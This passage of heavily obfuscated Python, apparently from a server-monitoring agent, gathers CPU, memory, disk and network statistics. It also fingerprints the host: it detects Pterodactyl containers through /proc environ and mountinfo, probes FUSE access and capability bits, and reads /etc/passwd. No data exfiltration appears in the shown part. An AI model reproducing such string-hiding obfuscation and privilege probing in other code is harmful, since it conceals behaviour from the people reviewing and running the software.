        if _marks_file_contains(os.path.join(MARKS_PROC_ROOT, codecs.decode('\\u0073\\u0065\\u006c\\u0066', 'unicode_escape'), codecs.decode('\\u006d\\u006f\\u0075\\u006e\\u0074\\u0069\\u006e\\u0066\\u006f', 'unicode_escape')), b'/var/lib/pterodactyl/'):
            return True
        for O0_var_273 in (codecs.decode('\\u0073\\u0065\\u006c\\u0066', 'unicode_escape'), codecs.decode('\\u0031', 'unicode_escape')):
            O0_var_274 = _marks_read_text(os.path.join(MARKS_PROC_ROOT, O0_var_273, codecs.decode('\\u0065\\u006e\\u0076\\u0069\\u0072\\u006f\\u006e', 'unicode_escape')))
            if not O0_var_274:
                continue
            O0_var_275 = O0_var_274.split(codecs.decode('\\u0000', 'unicode_escape'))
            O0_var_276 = any((O0_var_277.startswith(codecs.decode('\\u0050\\u005f\\u0053\\u0045\\u0052\\u0056\\u0045\\u0052\\u005f\\u0055\\u0055\\u0049\\u0044\\u003d', 'unicode_escape')) for O0_var_277 in O0_var_275))
            O0_var_278 = any((O0_var_279.startswith(codecs.decode('\\u0050\\u005f\\u0053\\u0045\\u0052\\u0056\\u0045\\u0052\\u005f\\u004c\\u004f\\u0043\\u0041\\u0054\\u0049\\u004f\\u004e\\u003d', 'unicode_escape')) for O0_var_279 in O0_var_275))
            if O0_var_276 and O0_var_278:
                return True
        O0_var_280 = (_marks_read_text(os.path.join(MARKS_ETC_ROOT, codecs.decode('\\u0068\\u006f\\u0073\\u0074\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'))) or codecs.decode('', 'unicode_escape')).strip().lower()
        if not _UUID_RE.match(O0_var_280):
            return False
        if not os.path.isdir(os.path.join(MARKS_ROOT, codecs.decode('\\u0068\\u006f\\u006d\\u0065', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0061\\u0069\\u006e\\u0065\\u0072', 'unicode_escape'))):
            return False
        O0_var_281 = getattr(os, codecs.decode('\\u0067\\u0065\\u0074\\u0065\\u0075\\u0069\\u0064', 'unicode_escape'), None)
        if O0_var_281 is None:
            return False
        O0_var_282 = O0_var_281()
        O0_var_283 = _marks_read_text(os.path.join(MARKS_ETC_ROOT, codecs.decode('\\u0070\\u0061\\u0073\\u0073\\u0077\\u0064', 'unicode_escape')))
        if O0_var_283 is None:
            return False
        for O0_var_284 in O0_var_283.splitlines():
            O0_var_285 = O0_var_284.split(codecs.decode('\\u003a', 'unicode_escape'))
            if len(O0_var_285) > 2 and O0_var_285[2].isdigit() and (int(O0_var_285[2]) == O0_var_282):
                return False
        return os.path.exists(os.path.join(MARKS_ROOT, codecs.decode('\\u002e\\u0064\\u006f\\u0063\\u006b\\u0065\\u0072\\u0065\\u006e\\u0076', 'unicode_escape'))) or os.path.exists(os.path.join(MARKS_RUN_ROOT, codecs.decode('\\u002e\\u0063\\u006f\\u006e\\u0074\\u0061\\u0069\\u006e\\u0065\\u0072\\u0065\\u006e\\u0076', 'unicode_escape')))

    def _mark_systemd(self) -> bool:
        if not os.path.isdir(os.path.join(MARKS_RUN_ROOT, codecs.decode('\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d\\u0064', 'unicode_escape'), codecs.decode('\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d', 'unicode_escape'))):
            return False
        if not (os.path.exists(os.path.join(MARKS_RUN_ROOT, codecs.decode('\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d\\u0064', 'unicode_escape'), codecs.decode('\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065', 'unicode_escape'))) or os.path.exists(os.path.join(MARKS_RUN_ROOT, codecs.decode('\\u0064\\u0062\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d\\u005f\\u0062\\u0075\\u0073\\u005f\\u0073\\u006f\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')))):
            return False
        if not _marks_systemctl_locatable():
            return False
        O0_var_286 = _marks_read_text(os.path.join(MARKS_PROC_ROOT, codecs.decode('\\u0031', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u006d\\u006d', 'unicode_escape')))
        if O0_var_286 and O0_var_286.strip() and (codecs.decode('\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d\\u0064', 'unicode_escape') not in O0_var_286.strip().lower()):
            return False
        if not O0_var_286:
            try:
                O0_var_287 = os.readlink(os.path.join(MARKS_PROC_ROOT, codecs.decode('\\u0031', 'unicode_escape'), codecs.decode('\\u0065\\u0078\\u0065', 'unicode_escape')))
            except OSError:
                O0_var_287 = codecs.decode('', 'unicode_escape')
            if O0_var_287 and codecs.decode('\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d\\u0064', 'unicode_escape') not in os.path.basename(O0_var_287).lower():
                return False
        return True

    def _mark_fuse(self) -> bool:
        if not _marks_char_device_rw(os.path.join(MARKS_DEV_ROOT, codecs.decode('\\u0066\\u0075\\u0073\\u0065', 'unicode_escape')), 10, 229):
            return False
        if _marks_cap_eff_bit(21):
            return True
        for O0_var_288 in (codecs.decode('\\u0075\\u0073\\u0072\\u002f\\u0062\\u0069\\u006e\\u002f\\u0066\\u0075\\u0073\\u0065\\u0072\\u006d\\u006f\\u0075\\u006e\\u0074\\u0033', 'unicode_escape'), codecs.decode('\\u0062\\u0069\\u006e\\u002f\\u0066\\u0075\\u0073\\u0065\\u0072\\u006d\\u006f\\u0075\\u006e\\u0074\\u0033', 'unicode_escape'), codecs.decode('\\u0075\\u0073\\u0072\\u002f\\u0062\\u0069\\u006e\\u002f\\u0066\\u0075\\u0073\\u0065\\u0072\\u006d\\u006f\\u0075\\u006e\\u0074', 'unicode_escape'), codecs.decode('\\u0062\\u0069\\u006e\\u002f\\u0066\\u0075\\u0073\\u0065\\u0072\\u006d\\u006f\\u0075\\u006e\\u0074', 'unicode_escape')):
            O0_var_289 = os.path.join(MARKS_ROOT, O0_var_288)
            try:
                O0_var_290 = os.stat(O0_var_289)
            except OSError:
                continue
            if stat.S_ISREG(O0_var_290.st_mode) and O0_var_290.st_mode & stat.S_ISUID and os.access(O0_var_289, os.X_OK):
                return True
        return False

    def _mark_netadmin(self) -> bool:
        return _marks_cap_eff_bit(12)

    async def get_realtime_info(self) -> Dict[str, Any]:
        O0_var_291 = await self._get_cpu_usage()
        O0_var_292 = await self._get_network_stats()
        O0_var_293 = await self._get_memory_info()
        O0_var_294 = await self._get_disk_info()
        try:
            O0_var_295 = len(psutil.pids())
        except Exception as e:
            O0_var_295 = 0
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u8fdb\\u7a0b\\u6570\\u5931\\u8d25\\uff1a', 'unicode_escape') + str(e), 11)
        O0_var_296 = {codecs.decode('\\u0063\\u0070\\u0075', 'unicode_escape'): {codecs.decode('\\u0075\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): O0_var_291}, codecs.decode('\\u0072\\u0061\\u006d', 'unicode_escape'): {codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): O0_var_293[codecs.decode('\\u0072\\u0061\\u006d\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape')], codecs.decode('\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): O0_var_293[codecs.decode('\\u0072\\u0061\\u006d\\u005f\\u0075\\u0073\\u0065\\u0064', 'unicode_escape')]}, codecs.decode('\\u0073\\u0077\\u0061\\u0070', 'unicode_escape'): {codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): O0_var_293[codecs.decode('\\u0073\\u0077\\u0061\\u0070\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape')], codecs.decode('\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): O0_var_293[codecs.decode('\\u0073\\u0077\\u0061\\u0070\\u005f\\u0075\\u0073\\u0065\\u0064', 'unicode_escape')]}, codecs.decode('\\u006c\\u006f\\u0061\\u0064', 'unicode_escape'): {codecs.decode('\\u006c\\u006f\\u0061\\u0064\\u0031', 'unicode_escape'): round(psutil.getloadavg()[0] if hasattr(psutil, codecs.decode('\\u0067\\u0065\\u0074\\u006c\\u006f\\u0061\\u0064\\u0061\\u0076\\u0067', 'unicode_escape')) and psutil.getloadavg() else 0, 2), codecs.decode('\\u006c\\u006f\\u0061\\u0064\\u0035', 'unicode_escape'): round(psutil.getloadavg()[1] if hasattr(psutil, codecs.decode('\\u0067\\u0065\\u0074\\u006c\\u006f\\u0061\\u0064\\u0061\\u0076\\u0067', 'unicode_escape')) and psutil.getloadavg() else 0, 2), codecs.decode('\\u006c\\u006f\\u0061\\u0064\\u0031\\u0035', 'unicode_escape'): round(psutil.getloadavg()[2] if hasattr(psutil, codecs.decode('\\u0067\\u0065\\u0074\\u006c\\u006f\\u0061\\u0064\\u0061\\u0076\\u0067', 'unicode_escape')) and psutil.getloadavg() else 0, 2)}, codecs.decode('\\u0064\\u0069\\u0073\\u006b', 'unicode_escape'): {codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): O0_var_294[codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape')], codecs.decode('\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): O0_var_294[codecs.decode('\\u0075\\u0073\\u0065\\u0064', 'unicode_escape')]}, codecs.decode('\\u006e\\u0065\\u0074\\u0077\\u006f\\u0072\\u006b', 'unicode_escape'): {codecs.decode('\\u0075\\u0070', 'unicode_escape'): O0_var_292[codecs.decode('\\u0075\\u0070', 'unicode_escape')], codecs.decode('\\u0064\\u006f\\u0077\\u006e', 'unicode_escape'): O0_var_292[codecs.decode('\\u0064\\u006f\\u0077\\u006e', 'unicode_escape')], codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u0055\\u0070', 'unicode_escape'): O0_var_292[codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u005f\\u0075\\u0070', 'unicode_escape')], codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u0044\\u006f\\u0077\\u006e', 'unicode_escape'): O0_var_292[codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c\\u005f\\u0064\\u006f\\u0077\\u006e', 'unicode_escape')]}, codecs.decode('\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u0073', 'unicode_escape'): {codecs.decode('\\u0074\\u0063\\u0070', 'unicode_escape'): await self._get_tcp_connections(), codecs.decode('\\u0075\\u0064\\u0070', 'unicode_escape'): await self._get_udp_connections()}, codecs.decode('\\u0075\\u0070\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'): int(time.time() - psutil.boot_time()), codecs.decode('\\u0070\\u0072\\u006f\\u0063\\u0065\\u0073\\u0073', 'unicode_escape'): O0_var_295, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): codecs.decode('', 'unicode_escape')}
        Logger.debug(codecs.decode('\\u5b9e\\u65f6\\u76d1\\u63a7\\u6570\\u636e\\u003a\\u0020', 'unicode_escape') + str(json.dumps(O0_var_296, indent=2)), 12)
        return O0_var_296

    def _get_cpu_name(self) -> str:
        try:
            if platform.system() == codecs.decode('\\u0057\\u0069\\u006e\\u0064\\u006f\\u0077\\u0073', 'unicode_escape'):
                import winreg
                O0_var_297 = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, codecs.decode('\\u0048\\u0041\\u0052\\u0044\\u0057\\u0041\\u0052\\u0045\\u005c\\u0044\\u0045\\u0053\\u0043\\u0052\\u0049\\u0050\\u0054\\u0049\\u004f\\u004e\\u005c\\u0053\\u0079\\u0073\\u0074\\u0065\\u006d\\u005c\\u0043\\u0065\\u006e\\u0074\\u0072\\u0061\\u006c\\u0050\\u0072\\u006f\\u0063\\u0065\\u0073\\u0073\\u006f\\u0072\\u005c\\u0030', 'unicode_escape'))
                O0_var_298 = winreg.QueryValueEx(O0_var_297, codecs.decode('\\u0050\\u0072\\u006f\\u0063\\u0065\\u0073\\u0073\\u006f\\u0072\\u004e\\u0061\\u006d\\u0065\\u0053\\u0074\\u0072\\u0069\\u006e\\u0067', 'unicode_escape'))[0]
                winreg.CloseKey(O0_var_297)
                return O0_var_298.strip()
            else:
                with open(codecs.decode('\\u002f\\u0070\\u0072\\u006f\\u0063\\u002f\\u0063\\u0070\\u0075\\u0069\\u006e\\u0066\\u006f', 'unicode_escape'), codecs.decode('\\u0072', 'unicode_escape')) as O0_var_299:
                    for O0_var_300 in O0_var_299:
                        if O0_var_300.strip().startswith(codecs.decode('\\u006d\\u006f\\u0064\\u0065\\u006c\\u0020\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')):
                            return O0_var_300.split(codecs.decode('\\u003a', 'unicode_escape'))[1].strip()
        except Exception as e:
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u0043\\u0050\\u0055\\u540d\\u79f0\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e), 11)
        return codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e\\u0020\\u0043\\u0050\\u0055', 'unicode_escape')

    async def _get_cpu_usage(self) -> float:
        try:
            O0_var_301 = psutil.cpu_times()
            async with SystemInfoCollector._cpu_init_lock:
                if SystemInfoCollector._last_cpu_times is None:
                    SystemInfoCollector._last_cpu_times = O0_var_301
                    await asyncio.sleep(0.1)
                    O0_var_301 = psutil.cpu_times()
                O0_var_302 = SystemInfoCollector._last_cpu_times
                SystemInfoCollector._last_cpu_times = O0_var_301
            O0_var_303 = sum(O0_var_301) - sum(O0_var_302)
            O0_var_304 = O0_var_301.idle - O0_var_302.idle
            if O0_var_303 <= 0:
                return 0.0
            O0_var_305 = (O0_var_303 - O0_var_304) / O0_var_303 * 100
            return round(max(0.0, min(100.0, O0_var_305)), 2)
        except Exception as e:
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u0043\\u0050\\u0055\\u4f7f\\u7528\\u7387\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e), 12)
            return 0.0

    def _get_container_mem_limit(self) -> int:
        try:
            if os.path.exists(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u006d\\u0061\\u0078', 'unicode_escape')):
                with open(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u006d\\u0061\\u0078', 'unicode_escape'), codecs.decode('\\u0072', 'unicode_escape')) as O0_var_306:
                    O0_var_307 = O0_var_306.read().strip()
                    if O0_var_307 != codecs.decode('\\u006d\\u0061\\u0078', 'unicode_escape'):
                        return int(O0_var_307)
        except (OSError, ValueError):
            pass
        try:
            if os.path.exists(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u006c\\u0069\\u006d\\u0069\\u0074\\u005f\\u0069\\u006e\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')):
                with open(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u006c\\u0069\\u006d\\u0069\\u0074\\u005f\\u0069\\u006e\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape'), codecs.decode('\\u0072', 'unicode_escape')) as O0_var_306:
                    O0_var_307 = int(O0_var_306.read().strip())
                    if O0_var_307 < 9223372036854771712:
                        return O0_var_307
        except (OSError, ValueError):
            pass
        return psutil.virtual_memory().total

    def _get_container_mem_usage(self) -> int:
        if os.path.exists(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u0063\\u0075\\u0072\\u0072\\u0065\\u006e\\u0074', 'unicode_escape')) and os.path.exists(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u0073\\u0074\\u0061\\u0074', 'unicode_escape')):
            try:
                with open(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u0063\\u0075\\u0072\\u0072\\u0065\\u006e\\u0074', 'unicode_escape'), codecs.decode('\\u0072', 'unicode_escape')) as O0_var_308:
                    O0_var_309 = int(O0_var_308.read().strip())
                O0_var_310 = 0
                with open(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u0073\\u0074\\u0061\\u0074', 'unicode_escape'), codecs.decode('\\u0072', 'unicode_escape')) as O0_var_308:
                    for O0_var_311 in O0_var_308:
                        O0_var_312 = O0_var_311.strip().split()
                        if len(O0_var_312) == 2 and O0_var_312[0] == codecs.decode('\\u0066\\u0069\\u006c\\u0065', 'unicode_escape'):
                            O0_var_310 = int(O0_var_312[1])
                            break
                return max(0, O0_var_309 - O0_var_310)
            except (OSError, ValueError):
                pass
        if os.path.exists(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u0075\\u0073\\u0061\\u0067\\u0065\\u005f\\u0069\\u006e\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')) and os.path.exists(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u0073\\u0074\\u0061\\u0074', 'unicode_escape')):
            try:
                with open(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u0075\\u0073\\u0061\\u0067\\u0065\\u005f\\u0069\\u006e\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape'), codecs.decode('\\u0072', 'unicode_escape')) as O0_var_308:
                    O0_var_309 = int(O0_var_308.read().strip())
                O0_var_313 = 0
                with open(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0066\\u0073\\u002f\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002f\\u006d\\u0065\\u006d\\u006f\\u0072\\u0079\\u002e\\u0073\\u0074\\u0061\\u0074', 'unicode_escape'), codecs.decode('\\u0072', 'unicode_escape')) as O0_var_308:
                    for O0_var_311 in O0_var_308:
                        O0_var_312 = O0_var_311.strip().split()
                        if len(O0_var_312) == 2 and O0_var_312[0] == codecs.decode('\\u0063\\u0061\\u0063\\u0068\\u0065', 'unicode_escape'):
                            O0_var_313 = int(O0_var_312[1])
                            break
                return max(0, O0_var_309 - O0_var_313)
            except (OSError, ValueError):
                pass
        return psutil.virtual_memory().used

    async def _get_memory_info(self) -> Dict[str, int]:
        try:
            O0_var_314 = self._get_container_mem_limit()
            O0_var_315 = self._get_container_mem_usage()
            O0_var_316 = psutil.swap_memory()
            return {codecs.decode('\\u0072\\u0061\\u006d\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): O0_var_314, codecs.decode('\\u0072\\u0061\\u006d\\u005f\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): O0_var_315, codecs.decode('\\u0073\\u0077\\u0061\\u0070\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): O0_var_316.total, codecs.decode('\\u0073\\u0077\\u0061\\u0070\\u005f\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): O0_var_316.used}
        except Exception as e:
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u5185\\u5b58\\u4fe1\\u606f\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e), 12)
            return {codecs.decode('\\u0072\\u0061\\u006d\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): 0, codecs.decode('\\u0072\\u0061\\u006d\\u005f\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): 0, codecs.decode('\\u0073\\u0077\\u0061\\u0070\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): 0, codecs.decode('\\u0073\\u0077\\u0061\\u0070\\u005f\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): 0}

    def _get_physical_disk_device(self, O0_var_317: str) -> Optional[str]:
        if platform.system() != codecs.decode('\\u004c\\u0069\\u006e\\u0075\\u0078', 'unicode_escape'):
            return O0_var_317
        import re
        O0_var_318 = O0_var_317.replace(codecs.decode('\\u002f\\u0064\\u0065\\u0076\\u002f', 'unicode_escape'), codecs.decode('', 'unicode_escape'))
        if not O0_var_318:
            return None
        if re.match(codecs.decode('\\u005e\\u005b\\u0061\\u002d\\u007a\\u0041\\u002d\\u005a\\u0030\\u002d\\u0039\\u005c\\u002e\\u005c\\u002d\\u005f\\u005d\\u002b\\u003a', 'unicode_escape'), O0_var_318) or O0_var_318.startswith(codecs.decode('\\u002f\\u002f', 'unicode_escape')):
            return O0_var_317
        O0_var_319 = [codecs.decode('\\u005e\\u0028\\u006d\\u0064\\u005b\\u0030\\u002d\\u0039\\u005d\\u002b\\u0029\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u0028\\u0073\\u0064\\u005b\\u0061\\u002d\\u007a\\u005d\\u002b\\u0029\\u005c\\u0064\\u002a\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u0028\\u0076\\u0064\\u005b\\u0061\\u002d\\u007a\\u005d\\u002b\\u0029\\u005c\\u0064\\u002a\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u0028\\u0078\\u0076\\u0064\\u005b\\u0061\\u002d\\u007a\\u005d\\u002b\\u0029\\u005c\\u0064\\u002a\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u0028\\u006d\\u006d\\u0063\\u0062\\u006c\\u006b\\u005c\\u0064\\u002b\\u0029\\u0070\\u003f\\u005c\\u0064\\u002a\\u0024', 'unicode_escape'), codecs.decode('\\u005e\\u0028\\u006e\\u0076\\u006d\\u0065\\u005c\\u0064\\u002b\\u006e\\u005c\\u0064\\u002b\\u0029\\u0070\\u003f\\u005c\\u0064\\u002a\\u0024', 'unicode_escape')]
        for O0_var_320 in O0_var_319:
            O0_var_321 = re.match(O0_var_320, O0_var_318)
            if O0_var_321:
                return codecs.decode('\\u002f\\u0064\\u0065\\u0076\\u002f', 'unicode_escape') + str(O0_var_321.group(1))
        if not re.search(codecs.decode('\\u005c\\u0064', 'unicode_escape'), O0_var_318):
            return O0_var_317
        O0_var_322 = codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0062\\u006c\\u006f\\u0063\\u006b\\u002f', 'unicode_escape') + str(O0_var_318)
        if os.path.exists(O0_var_322):
            O0_var_323 = os.path.realpath(os.path.dirname(O0_var_322))
            O0_var_324 = os.path.realpath(O0_var_322)
            if not os.path.isdir(O0_var_324):
                O0_var_325 = os.path.dirname(O0_var_323)
                if O0_var_325.endswith(codecs.decode('\\u002f\\u0073\\u0079\\u0073\\u002f\\u0062\\u006c\\u006f\\u0063\\u006b', 'unicode_escape')):
                    O0_var_326 = os.path.basename(O0_var_323)
                    if self._is_physical_disk(codecs.decode('\\u002f\\u0064\\u0065\\u0076\\u002f', 'unicode_escape') + str(O0_var_326)):
                        return codecs.decode('\\u002f\\u0064\\u0065\\u0076\\u002f', 'unicode_escape') + str(O0_var_326)
        return None

    def _get_container_disk_info(self) -> Dict[str, int]:
        try:
            O0_var_327 = psutil.disk_usage(codecs.decode('\\u002f', 'unicode_escape'))
            return {codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): int(O0_var_327.total), codecs.decode('\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): int(O0_var_327.used)}
        except Exception as e:
            Logger.debug(codecs.decode('\\u005b\\u5bb9\\u5668\\u6a21\\u5f0f\\u005d\\u0020\\u83b7\\u53d6\\u78c1\\u76d8\\u4fe1\\u606f\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e), 15)
            return {codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): 0, codecs.decode('\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): 0}

    async def _get_host_disk_info(self) -> Dict[str, int]:
        try:
            O0_var_328 = 0
            O0_var_329 = 0
            O0_var_330 = set()
            O0_var_331 = psutil.disk_partitions(all=True)
            for O0_var_332 in O0_var_331:
                O0_var_333 = O0_var_332.device
                O0_var_334 = O0_var_332.mountpoint
                O0_var_335 = O0_var_332.fstype
                if O0_var_335 in {codecs.decode('\\u0074\\u006d\\u0070\\u0066\\u0073', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0076\\u0074\\u006d\\u0070\\u0066\\u0073', 'unicode_escape'), codecs.decode('\\u006f\\u0076\\u0065\\u0072\\u006c\\u0061\\u0079', 'unicode_escape'), codecs.decode('\\u0073\\u0071\\u0075\\u0061\\u0073\\u0068\\u0066\\u0073', 'unicode_escape'), codecs.decode('\\u0070\\u0072\\u006f\\u0063', 'unicode_escape'), codecs.decode('\\u0073\\u0079\\u0073\\u0066\\u0073', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0062\\u0075\\u0067\\u0066\\u0073', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067\\u0066\\u0073', 'unicode_escape'), codecs.decode('\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape'), codecs.decode('\\u0063\\u0067\\u0072\\u006f\\u0075\\u0070\\u0032', 'unicode_escape'), codecs.decode('\\u0070\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'), codecs.decode('\\u0062\\u0070\\u0066', 'unicode_escape'), codecs.decode('\\u0074\\u0072\\u0061\\u0063\\u0065\\u0066\\u0073', 'unicode_escape'), codecs.decode('\\u0073\\u0065\\u0063\\u0075\\u0072\\u0069\\u0074\\u0079\\u0066\\u0073', 'unicode_escape'), codecs.decode('\\u0065\\u0066\\u0069\\u0076\\u0061\\u0072\\u0066\\u0073', 'unicode_escape')}:
                    continue
                O0_var_336 = self._get_physical_disk_device(O0_var_333)
                if not O0_var_336 or O0_var_336 in O0_var_330:
                    continue
                if not self._is_physical_disk(O0_var_336):
                    continue
                try:
                    O0_var_337 = psutil.disk_usage(O0_var_334)
                    O0_var_328 += O0_var_337.total
                    O0_var_329 += O0_var_337.used
                    O0_var_330.add(O0_var_336)
                except (PermissionError, OSError):
                    continue
            return {codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): O0_var_328, codecs.decode('\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): O0_var_329}
        except Exception as e:
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u78c1\\u76d8\\u4fe1\\u606f\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e), 15)
            return {codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): 0, codecs.decode('\\u0075\\u0073\\u0065\\u0064', 'unicode_escape'): 0}

    async def _get_disk_info(self, O0_var_338: Optional[str]=None) -> Dict[str, int]:
        if O0_var_338 is None:
            O0_var_338 = self._get_virtualization()
        if O0_var_338 in [codecs.decode('\\u0044\\u006f\\u0063\\u006b\\u0065\\u0072', 'unicode_escape'), codecs.decode('\\u004c\\u0078\\u0063', 'unicode_escape'), codecs.decode('\\u0050\\u006f\\u0064\\u006d\\u0061\\u006e', 'unicode_escape')]:
            return self._get_container_disk_info()
        return await self._get_host_disk_info()

    async def _get_disk_total(self, O0_var_339: Optional[str]=None) -> int:
        O0_var_340 = await self._get_disk_info(O0_var_339)
        return O0_var_340[codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape')]

    def _is_physical_disk(self, O0_var_341: str) -> bool:
        if platform.system() == codecs.decode('\\u0057\\u0069\\u006e\\u0064\\u006f\\u0077\\u0073', 'unicode_escape'):
